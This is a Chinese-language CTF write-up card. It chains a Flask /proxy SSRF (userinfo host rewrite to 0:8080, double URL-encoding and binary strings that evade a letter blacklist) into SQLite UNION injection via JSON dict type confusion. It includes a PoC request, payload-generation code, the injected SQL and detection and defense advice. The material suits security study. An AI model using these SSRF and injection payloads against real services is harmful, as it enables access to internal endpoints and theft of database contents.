---
id: web-python-flask-ssrf-proxy-letters-blacklist-double-encode-json-dict-sqli
title: Flask /proxy SSRF 全字母黑名单：@0:8080 userinfo 改写主机 + 二次 URL 编码与二进制串绕过，JSON 对象 name 类型混淆后打 SQLite 注入
type: scenario
domain: web
path: web/python
technique: flask-proxy-ssrf-letters-blacklist-double-encode-json-dict-sqli
tags:
- flask
- python
- ssrf
- waf-bypass
- url-encoding
- type-confusion
- sqli
- sqlite
- json
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T04:00:29+08:00'
  notes: 已对照原文 app.py 与截图核对：/proxy 拼接 http://lamentxu.top + url、string.ascii_letters 与点黑名单；@0:8080 userinfo 改写真实主机满足 127.0.0.1；图32 实测 url=@0:8080/1337?0=%2561...%2569&1=二进制串；binary_to_string 每8位转字符后 json.loads；name 为 dict 时 len=键数、单引号/右括号成员判断被绕过（图29/31），图30 字典 repr 闭合进 UPPER 链后 union 注入，图32 返回 flag Do4t_bEl1eve_in_FaTe_Y1s_Y0u_2_a_Js0n_ge1nus 实测成功。原文未给受影响版本，不设 affected_versions；未本机复跑；dedup 除自匹配外为相关非同一链。
url: /docs/web/python/web-python-flask-ssrf-proxy-letters-blacklist-double-encode-json-dict-sqli/
draft: false
kb_aliases:
- 全字母黑名单 SSRF
- '@0:8080 改写主机'
- 二次 URL 编码绕过
- 二进制串传参绕过字母过滤
- JSON 对象 name 类型混淆
- sqlite UPPER 注入
---

## 一句话结论

Flask `/proxy` 把用户 `url` 拼到 `http://lamentxu.top` 后交给 `requests.get`，但会拒绝 `url` 中的任何 ASCII 字母和 `.`。可以用 `url=@0:8080/1337?...` 让 `lamentxu.top` 变成 URL userinfo、真实请求主机变为 `0:8080`（本机），同时把所有需要的字母写成二次百分号编码（`%2561`：requests 发送前解码一次、Flask 解析 query 再解码一次）或纯 0/1 二进制串（服务端 `binary_to_string` 还原），从而在不含字母的情况下访问仅限 127.0.0.1 的 `/1337`。`/1337` 的 `name` 再传入 JSON 对象（dict）：`len(name)` 变成键个数、`'`/`)` 检查只在字典键上做精确匹配，而 dict 的 repr 会进入 f-string SQL 闭合引号，最终用 UNION 注入取 flag。

## 原理

- **入口与 WAF**：`/proxy` 取 `url = request.args.get('url')`，`blacklist = string.ascii_letters`，`for i in blacklist: if i in url: 403`；另有 `if "." in url: 403`。之后 `target_url = "http://lamentxu.top" + url; requests.get(target_url)`。
- **主机改写（userinfo）**：URL `http://lamentxu.top@0:8080/1337?...` 中 `lamentxu.top` 是 userinfo，真正 host 是 `0:8080`；请求从服务端发起即满足 `/1337` 的 `request.remote_addr == '127.0.0.1'` 判断。`0` 在 Linux 上作为目的地址会路由到本机。
- **字母检查的编码绕过**：`url` 参数原文不能含字母，但目标 URL 需要 `1337`（数字可以）、参数值 `abcdefghi` 与 JSON 文本。`requests` 在准备 URL 时会做一次百分号解码，Werkzeug/Flask 解析 query 时再解码一次，因此对被检查的原文做二次编码：`a` → `%61` → `%2561`；`%2561` 中只有 `%`、数字，不含字母。文章对 `/1337?0=abcdefghi` 使用 `%2561%2562...%2569`。
- **二进制串兜底**：`/1337` 的第二个参数会先经 `binary_to_string()`：每 8 个字符按 2 进制转成一个字节再拼成字符串，之后才 `json.loads`。把整个 JSON 文本转成 `0/1` 字符串传入——全是数字，天然不含字母，也不需要百分号编码，绕开字母表过滤。
- **JSON 类型混淆绕过 name 校验**：`name = req['name']`。若 JSON 里 `name` 是对象（dict）：
  - `len(name) > 6` 变成"键的个数 > 6"；
  - `if '\'' in name` / `if ')' in name` 是字典成员判断，只有存在**恰好等于** `'` 或 `)` 的键才为真；把 payload 放进键名（如 `{"')))))) -- a":"x"}`）即可通过；
  - 随后 `db_search(name)` 用 f-string 拼 SQL：`SELECT FATE FROM FATETABLE WHERE NAME=UPPER(...('{code}'))`，`code` 为 dict 时按 Python repr 插入（`{'...': 'x'}`，带单引号），从而闭合外层字符串、注入 UNION/注释。
- **为什么成立**：所有防护都在「原始输入字符串」层做字面检查，而真实执行发生在解码/反序列化/类型转换之后（二次解码、二进制还原、dict repr），检查对象与执行对象不同。SQL 侧 `UPPER()` 嵌套与 sqlite 不影响注入。
- **说明**：文章解释中提到最终 `name="LAMENTXU"` 的上下文用双引号，构造闭合/UNION 的具体键名需要按语句调整（原文以截图展示调试结果）；本卡记录机制，精确 payload 以目标 SQL 为准。

## 触发条件

- Flask 应用存在「前缀拼接 + requests 访问用户 url」的 SSRF，且黑名单只按字符集（字母/点）过滤原始参数。
- 内部接口仅允许 127.0.0.1 访问，但 SSRF 由服务端发起可满足。
- 可向 SSRF 目标传递参数；目标参数会经过二进制/编码类转换后才做格式解析（本例 `binary_to_string` + `json.loads`）。
- 字符串长度/字符检查未覆盖 JSON 反序列化后的类型（把对象当字符串检查）。
- 目标为 sqlite（或其它对 dict 字符串表示敏感）且 SQL 由 f-string/拼接构建。

## 利用步骤

1. 访问 `/proxy?url=@0:8080/1337?0=<二次编码的 abcdefghi>&1=<JSON 的二进制串>`；确认 `/1337` 的 localhost 校验被 SSRF 满足。
2. 用 Python 把目标 JSON（含恶意 `name` 键值）转成 8 位二进制串：`''.join(f'{ord(c):08b}' for c in json_text)`。
3. 先把 `name` 设为普通字符串确认 SQL 正常，再改成 dict：`{"name":{"')))))) -- a":"x"}}` 之类，观察长度/引号检查被绕过。
4. 按目标 SQL 调整闭合与注释（`--` 后需空格/换行，sqlite 注释规则），加 `UNION SELECT` 读取 FATETABLE/flag。
5. 若 `%` 二次编码受干扰，可改为把所有字母参数都放进二进制串参数，路径中的字母用数字/编码等价物替代。

## PoC

```text
GET /proxy?url=@0:8080/1337?0=%2561%2562%2563%2564%2565%2566%2567%2568%2569&1=<二进制串> HTTP/1.1
Host: target
```

```python
import json
payload = {"name": {"')))))) union select FATE FROM FATETABLE WHERE NAME=\"LAMENTXU\"--+": "1"}}
json_text = json.dumps(payload)
binary = ''.join(f'{ord(c):08b}' for c in json_text)  # 全 0/1，绕过字母黑名单
# /1337?0=%2561%2562%2563%2564%2565%2566%2567%2568%2569&1= + binary
```

实测请求（原文截图）：`/proxy?url=@0:8080/1337?0=%2561%2562%2563%2564%2565%2566%2567%2568%2569&1=<上面生成的 0/1 串>`，返回
`{"Fate":"2024 Send you a flag{Do4t_bElievE_in_FatE_Y1s_Y0u_2_a_Js0n_ge1nus!}"}`。
SQL 侧生成的语句为 `... WHERE NAME=UPPER(UPPER(...('{')))))) union select FATE FROM FATETABLE WHERE NAME="LAMENTXU"--+': '1'}'))))`：dict repr 的键单引号闭合外层字符串，`--+` 注释剩余部分，UNION 取出双引号形式的目标行。

说明：payload 已在原文环境实测（截图 28-32），完整 dict 键/UNION 语句可按目标 SQL 调整；未在本机复跑。

## 变体与关联

- SSRF URL 解析绕过通用面见 [[web-generic-ssrf]] 下卡片（userinfo、短地址、DNS rebinding、重定向等）；本卡是在「全字母黑名单」约束下的编码层组合。
- JSON/类型混淆绕过校验的通用思路：检查函数假设输入为 str，实际传入 list/dict 后 `len()` 语义与成员判断改变；与 PHP 数组绕过 md5/strcmp 同类。
- SQL 注入侧可参考 [[web-generic-sqli-blind-ascii-case-restore-login]] 等 sqlite/盲注卡；本卡利用 dict repr 制造闭合。
- 边界：黑名单改为白名单/正则、检查在解码后进行、禁用 requests 或限制出网、SQL 改为参数化后失效。

## 检测与防御

- **SSRF**：目标 URL 用 `urllib.parse.urlparse` 解析后校验 host 白名单（禁止 userinfo、禁止 0/127.0.0.1/内网段），禁用重定向或逐跳校验；不要用字符串前缀拼接。
- **编码一致性**：WAF/校验应在完整解码、归一化后的值上做，且与实际执行使用同一份数据。
- **类型校验**：JSON 字段先做类型断言（必须是 str 再检查长度/字符），不要依赖隐式转换和 repr。
- **SQL**：使用参数化查询；sqlite 的 UPPER/拼接不构成防护。
- **检测**：`url` 参数中出现 `@`、纯数字/IP 形式的内网 host、`%25` 二次编码、超长 0/1 串；JSON 请求出现对象类型却用于字符串位置的字段；SQL 日志出现 dict repr 片段或 UNION。
